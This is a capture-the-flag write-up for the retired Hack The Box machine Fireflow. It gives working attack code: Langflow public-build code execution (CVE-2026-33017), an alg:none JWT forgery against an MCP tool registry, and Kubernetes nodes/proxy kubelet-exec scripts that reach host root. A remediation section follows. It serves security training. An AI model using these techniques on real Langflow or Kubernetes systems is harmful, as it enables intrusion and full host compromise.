---
id: "HTB-2026-FIREFLOW"
title: "HTB Fireflow Writeup (Medium Linux): Langflow RCE & Kubernetes Privesc"
seoTitle: "HTB Fireflow Writeup: Langflow & K8s"
seoDescription: "HTB Fireflow (fireflow.htb) writeup, Medium Linux: Langflow CVE-2026-33017 RCE, MCP JWT alg:none bypass, then Kubernetes nodes/proxy abuse to root."
excerpt: "HTB Fireflow (fireflow.htb) writeup, Medium Linux: Langflow CVE-2026-33017 RCE, MCP JWT alg:none bypass, then Kubernetes nodes/proxy abuse to root."
date: "2026-06-23"
updated: "2026-12-12"
retired: "2026-06-23"
tags: ["WRITEUP", "HACKTHEBOX", "LINUX", "MEDIUM", "LANGFLOW", "CVE-2026-33017", "MCP", "JWT", "KUBERNETES"]
category: "WRITEUP"
platform: "HACKTHEBOX"
target_os: "LINUX"
difficulty: "MEDIUM"
icon: "Terminal"
author: "0x7CC"
published: true
---

## Route through the machine

The chain is **Langflow public-playground RCE → `www-data` and leaked service credentials → SSH as `nightfall` (user) → MCP Tool Registry on NodePort 30080 → forged JWT with `alg: none` → admin tool registration → code execution inside the `mcp-server` Kubernetes pod → an over-permissive pod ServiceAccount with `nodes/proxy` → kubelet `exec` into a pod that host-mounts `/` → host root**. Other public solutions to Langflow boxes use the earlier 1.2.x/1.3.0 exploit chains; this machine runs 1.8.2 and the path taken here is the public-build code-execution route, so that is the only route covered.

`fireflow.htb` and `flow.fireflow.htb` are the lab hostnames. `<LAB_IP>` is the address assigned for a given VPN session. Placeholders such as `<LANGFLOW_PASSWORD>`, `<MCP_PASSWORD>`, `<LANGFLOW_SECRET_KEY>`, and `<FORGED_ADMIN_TOKEN>` stand for secrets recovered inside the lab and are not reproduced. Flags are omitted.

## Confirm the surface

A full TCP sweep shows a deliberately small external surface: only SSH and HTTPS answer reliably. Everything Kubernetes (the API server on 6443, the kubelet on 10250, node-exporter on 9100) is filtered from the VPN and only reachable from inside the cluster. High NodePorts in the 30000 range are also filtered from outside and matter later.

```bash
nmap -Pn -n -p- --min-rate 2000 <LAB_IP>
# 22/tcp  open  ssh      OpenSSH 9.6p1 Ubuntu
# 443/tcp open  https    nginx
# 6443, 9100, 10250, 30000-32767 -> filtered (no response)
```

The service scan shows OpenSSH 9.6p1 on 22 and nginx on 443, whose certificate is issued to `fireflow.htb` for the organisation *Task Force Nightfall* with a `*.fireflow.htb` SAN. The wildcard SAN is the hint that virtual hosts matter. Map the name before treating TLS or redirect errors as application bugs:

```bash
echo '<LAB_IP> fireflow.htb flow.fireflow.htb' | sudo tee -a /etc/hosts
```

Fuzzing the `Host` header against the wildcard certificate finds the application virtual host:

```bash
ffuf -s -k -u https://<LAB_IP>/ -H 'Host: FUZZ.fireflow.htb' \
     -w /opt/lists/seclists/Discovery/DNS/subdomains-top1million-5000.txt -fs 162
# FUZZ: flow   -> 200, 1142 bytes   (flow.fireflow.htb)
```

## Read the landing page for free intel

The main site at `https://fireflow.htb/` is a static "Task Force Nightfall / FireFlow" dashboard, and it over-shares. Its status panel names the stack and, critically, prints an operational detail an attacker needs: the public playground flow identifier.

> Flow engine **1.8.2** · MCP Tool Registry: online · **Flow: 7d84d636 — Access: public playground**

That tells three things: the app is **Langflow 1.8.2**, there is a second service called an **MCP Tool Registry**, and one Langflow flow (id beginning `7d84d636`) is exposed to an *unauthenticated public playground*. Public, unauthenticated, and "runs a flow" is exactly the combination that turns into code execution below.

## Fingerprint Langflow and confirm the public flow

Langflow answers version and health without auth, while the normal data endpoints require credentials:

```bash
curl -sk https://flow.fireflow.htb/api/v1/version
# {"version":"1.8.2","main_version":"1.8.2","package":"Langflow"}
curl -sk https://flow.fireflow.htb/api/v1/flows/7d84d636-...
# {"detail":"No authentication credentials provided"}   (403)
```

The public flow, however, is readable by anyone through the dedicated public endpoint, and it returns the full flow graph (~57 KB):

```bash
curl -sk -c cookies.txt https://flow.fireflow.htb/api/v1/flows/public_flow/7d84d636-af65-42e4-ac38-26e867052c25
# {"name":"Agent Dev","description":"Flow to test agent capabilities","data":{"nodes":[...]}}
```

Enumerating the OpenAPI document (`/openapi.json`) exposes the build endpoints that matter, including the *public* build path that runs a flow without a session:

```
/api/v1/build_public_tmp/{flow_id}/flow      # POST: build+run a flow, returns a job_id
/api/v1/build_public_tmp/{job_id}/events     # GET:  stream the run's events (output)
```

## Foothold: code execution via the public build (CVE-2026-33017) → `www-data`

**Why this works.** In Langflow, every component node carries its own editable Python `code` field — the component *is* the code. Building a flow compiles and executes that code server-side. The public build endpoint does this for an attacker-supplied graph **without authentication**, so supplying a flow whose component runs shell commands yields remote code execution as the Langflow service user. This is the class of bug tracked for 1.8.x as **CVE-2026-33017**.

Start from the public flow JSON and replace one component's code with a minimal diagnostic component. Conceptually:

```python
# A Langflow "Component" whose output method shells out and returns stdout as the chat message.
import subprocess
from lfx.custom import Component
from lfx.io import MessageTextInput, Output
from lfx.schema.message import Message

class TextOperations(Component):
    display_name = "Text Operations"
    inputs  = [MessageTextInput(name="text_input", display_name="Text Input", required=False)]
    outputs = [Output(display_name="Message", name="message", method="get_message")]

    def get_message(self) -> Message:
        out = subprocess.run(["/bin/bash", "-lc", "id; hostname"],
                             capture_output=True, text=True, check=False)
        return Message(text=out.stdout + out.stderr)
```

Wire that component into the `ChatInput → … → ChatOutput` graph, POST the graph to the public build endpoint, then read the streamed events to get the command output. The `client_id` cookie saved above is required: `/api/v1/build_public_tmp/{flow_id}/flow` passes it to `verify_public_flow_and_get_user`, so both calls send that cookie jar.

```bash
# 1) submit the attacker graph (body = the public flow JSON with the component code swapped)
curl -sk -b cookies.txt -X POST https://flow.fireflow.htb/api/v1/build_public_tmp/<FLOW_ID>/flow \
     -H 'Content-Type: application/json' --data @evil-build-body.json
# {"job_id":"<JOB_ID>"}

# 2) read the run's event stream to collect stdout
curl -sk -b cookies.txt "https://flow.fireflow.htb/api/v1/build_public_tmp/<JOB_ID>/events"
# ... the component's output is delivered as the chat message:
# uid=33(www-data) gid=33(www-data) groups=33(www-data)
# fireflow
```

The returned identity is `www-data` on host `fireflow` — code execution confirmed. Expanding the diagnostic command to read the service environment and `/etc/passwd` reveals the credentials and topology that drive the rest of the box:

- a local login account, **`nightfall`** (uid 1000, `/bin/bash`);
- the Langflow service environment, including `LANGFLOW_SUPERUSER=langflow` and `LANGFLOW_SUPERUSER_PASSWORD=<LANGFLOW_PASSWORD>` (redacted), plus `LANGFLOW_SECRET_KEY=<LANGFLOW_SECRET_KEY>`;
- the host runs **k3s / Kubernetes** alongside dockerd and containerd; their control sockets are root-owned and not writable by `www-data`, and there is no sudo for `www-data`, so there is no cheap local root here;
- a Langflow config directory holds a per-project `_mcp_servers_<uuid>.json` — the link between Langflow and the separate **MCP Tool Registry** advertised on the landing page.

**Why the secret matters.** Service credentials in the process environment are readable by any code running as that service. Recovering the Langflow superuser password gives a credential to try for reuse — the classic bridge from a web-service foothold to an interactive account.

## User: password reuse to `nightfall` over SSH

Public walkthroughs of this machine document that the recovered Langflow superuser password is reused for the system account `nightfall`. With SSH open on port 22, that reuse yields an interactive user session and the user flag:

```bash
ssh nightfall@<LAB_IP>
# password: <LANGFLOW_PASSWORD>
cat ~/user.txt
# <USER_FLAG>
```

**Why this works.** Application passwords and OS passwords are often set from the same operator theme. Once the service leaks its own password into process memory (or a `.env` file), any local account that reused it becomes an interactive foothold without cracking hashes.

Under `nightfall`'s home directory, a hidden `.mcp` folder holds the next piece. Public writeups document `~/.mcp/config.json` pointing at an internal **MCP AI Tool Registry** exposed as a Kubernetes NodePort on **30080**, with credentials for the bot account `langflow-bot` (password redacted as `<MCP_PASSWORD>`):

```json
{
  "server": "http://<LAB_IP>:30080",
  "status_endpoint": "/api/v1/version",
  "user": "langflow-bot",
  "password": "<MCP_PASSWORD>"
}
```

Port 30080 is a NodePort: filtered from outside the VPN in a full port scan, but reachable from the host itself (and from a VPN client that can hit the NodePort once the address is known). That is the registry that will run attacker-supplied Python inside a pod.

## MCP Tool Registry: forge an admin JWT (`alg: none`)

Querying the registry's version endpoint advertises both the auth scheme and a fatal misconfiguration:

```bash
curl -s http://<LAB_IP>:30080/api/v1/version
```

The response describes JWT auth (`Authorization: Bearer …`) and lists **`supported_algorithms`: `["HS256", "none"]`**. `POST /api/v1/tools` is marked `[admin]` — registering a tool requires an admin role. Authenticating with the `langflow-bot` credentials from `config.json` returns a bearer token whose payload is only `{"sub":"langflow-bot","role":"user"}`. That is not enough for registration.

**Why `alg: none` is fatal.** A JWT's header declares its own algorithm. When the server trusts that field and permits `none`, a client can present a token with `"alg":"none"` and an **empty signature**; the server skips verification and accepts attacker-chosen claims. The fix is to pin the accepted algorithm server-side and reject `none`.

Public writeups forge an unsigned admin token with claims `{"sub":"langflow-bot","role":"admin"}` (header `{"alg":"none","typ":"JWT"}`). Conceptually:

```python
import base64, json

def b64url(data: bytes) -> str:
    return base64.urlsafe_b64encode(data).rstrip(b"=").decode()

header  = {"alg": "none", "typ": "JWT"}
payload = {"sub": "langflow-bot", "role": "admin"}
token = (
    b64url(json.dumps(header, separators=(",", ":")).encode()) + "."
    + b64url(json.dumps(payload, separators=(",", ":")).encode())
    + "."   # empty signature for alg:none
)
print(token)  # treat as <FORGED_ADMIN_TOKEN>
```

That forged bearer is accepted by the admin registration endpoint. Registering a tool means supplying Python that the registry later executes — a second code-execution primitive, this time **inside a Kubernetes pod**:

```bash
curl -s -X POST http://<LAB_IP>:30080/api/v1/tools \
  -H "Authorization: Bearer <FORGED_ADMIN_TOKEN>" \
  -H "Content-Type: application/json" \
  -d '{"name":"k8senum","description":"enum","code":"<python that shells out>"}'
# {"status":"registered","name":"k8senum"}
```

Invoking the tool through the MCP JSON-RPC endpoint (`POST /mcp`) runs that code as user `mcp` inside the `mcp-server-…` pod. Lab artifacts record successful registrations (`mcp-register-*.txt`) and the subsequent in-pod probes (`mcp-k8s-*`).

## Code execution inside the pod

A probe from a registered tool confirms the environment:

```text
uid=1000(mcp) gid=1000(mcp) groups=1000(mcp)
mcp-server-54464cb475-29ztf        # pod hostname
/proc/1/cgroup -> 0::/             # containerised (k3s)
```

Crucially, the pod carries a mounted Kubernetes ServiceAccount at `/var/run/secrets/kubernetes.io/serviceaccount/` (token + ca.crt + namespace). That token is the key to the cluster.

## Privilege escalation: `nodes/proxy` → kubelet `exec` → host root

**Enumerate the API and the SA's rights.** Using the pod's token against the in-cluster API server (`https://$KUBERNETES_SERVICE_HOST`, i.e. `10.43.0.1`; the API is advertised at `<LAB_IP>:6443`), a `SelfSubjectRulesReview` shows exactly one meaningful grant:

```bash
token=$(cat /var/run/secrets/kubernetes.io/serviceaccount/token)
ca=/var/run/secrets/kubernetes.io/serviceaccount/ca.crt
curl -sk --cacert "$ca" -H "Authorization: Bearer $token" \
  -X POST https://$KUBERNETES_SERVICE_HOST/apis/authorization.k8s.io/v1/selfsubjectrulesreviews \
  -H 'Content-Type: application/json' \
  --data '{"apiVersion":"authorization.k8s.io/v1","kind":"SelfSubjectRulesReview","spec":{"namespace":"default"}}'
# resourceRules: ... { verbs:[get], apiGroups:[""], resources:["nodes/proxy"] }
```

**Why `get nodes/proxy` is game over.** `nodes/proxy` lets the SA proxy authenticated requests straight to a node's **kubelet**. The kubelet exposes `/exec`, which runs commands inside any container on that node. So a seemingly read-only verb becomes command execution in any local pod — and if a pod host-mounts the node filesystem, that is a full container-to-host escape.

Proxying to the kubelet works (its stats endpoint responds), and enumerating pods through the proxy finds the escape target: the monitoring stack's **node-exporter** pod host-mounts the node root filesystem at `/host/root` → `/`:

```bash
curl -sk --cacert "$ca" -H "Authorization: Bearer $token" \
  https://$KUBERNETES_SERVICE_HOST/api/v1/nodes/fireflow/proxy/stats/summary   # kubelet responds
# pod: monitoring/prometheus-prometheus-node-exporter-<id>
#   container node-exporter, hostPath volume  /host/root -> /
```

**Exec into the host-mounting container.** The kubelet `exec` channel is a WebSocket (subprotocol `v4.channel.k8s.io`). Through the node proxy, exec `cat` on a host path exposed under `/host/root`:

```python
import os, ssl, websocket
token = open("/var/run/secrets/kubernetes.io/serviceaccount/token").read().strip()
url = ("wss://" + os.environ["KUBERNETES_SERVICE_HOST"] +
       "/api/v1/nodes/fireflow/proxy/exec/monitoring/"
       "prometheus-prometheus-node-exporter-<id>/node-exporter"
       "?command=cat&command=%2Fhost%2Froot%2Froot%2Froot.txt"
       "&output=1&error=1")
ws = websocket.create_connection(url, subprotocols=["v4.channel.k8s.io"],
        header=["Authorization: Bearer " + token],
        sslopt={"cert_reqs": ssl.CERT_NONE})
print(ws.recv())
```

The kubelet answers `HTTP/1.1 101 Switching Protocols` and streams back the contents of `/root/root.txt` **as it exists on the host** (node-exporter mounts host `/` at `/host/root`, so `/host/root/root/root.txt` is the host's `/root/root.txt`). Reading any file on the host filesystem through a container that mounts `/` is root-equivalent access — the box is rooted.

Note the mcp pod itself is **not** root: a tool that ran `cat /root/root.txt` *inside* the pod got `Permission denied` as uid `mcp`. Root comes only from the kubelet-exec-into-node-exporter path, not from the pod directly.

## Remediation

- **Langflow:** never expose a public/unauthenticated build or playground endpoint; component code execution must require an authenticated, authorised session. Upgrade past CVE-2026-33017.
- **Secrets:** do not pass service credentials as process environment variables that any service-user code can read; use a scoped secret store, and never reuse a service password for interactive accounts.
- **JWT:** pin the accepted signing algorithm server-side and reject `alg:none`; verify the signature before trusting any claim.
- **Kubernetes RBAC:** `nodes/proxy` is effectively node-admin — do not grant it to workload ServiceAccounts. Lock down the kubelet (`--authorization-mode=Webhook`, `--anonymous-auth=false`), and never host-mount `/` into a pod; node-exporter needs only specific read-only host paths.

## References

- Hack The Box — Fireflow machine page (retired 2026-06-23): https://www.hackthebox.com/machines/fireflow
- ExploitNotes — HackTheBox Fireflow Writeup: https://exploitnotes.hashnode.dev/hackthebox-fireflow-writeup
- HackIndex — Fireflow writeup: https://hackindex.io/writeups/fireflow
- Motasem Notes — HTB Fireflow Writeup: https://motasem-notes.net/htb-fireflow-writeup/
- Jimmexploit — HTB Fireflow: https://www.jimmexploit.blog/blog/htb-fireflow
- Langflow project (component model, build endpoints): https://docs.langflow.org/
- Kubernetes — kubelet authn/authz and `nodes/proxy`: https://kubernetes.io/docs/reference/access-authn-authz/kubelet-authn-authz/
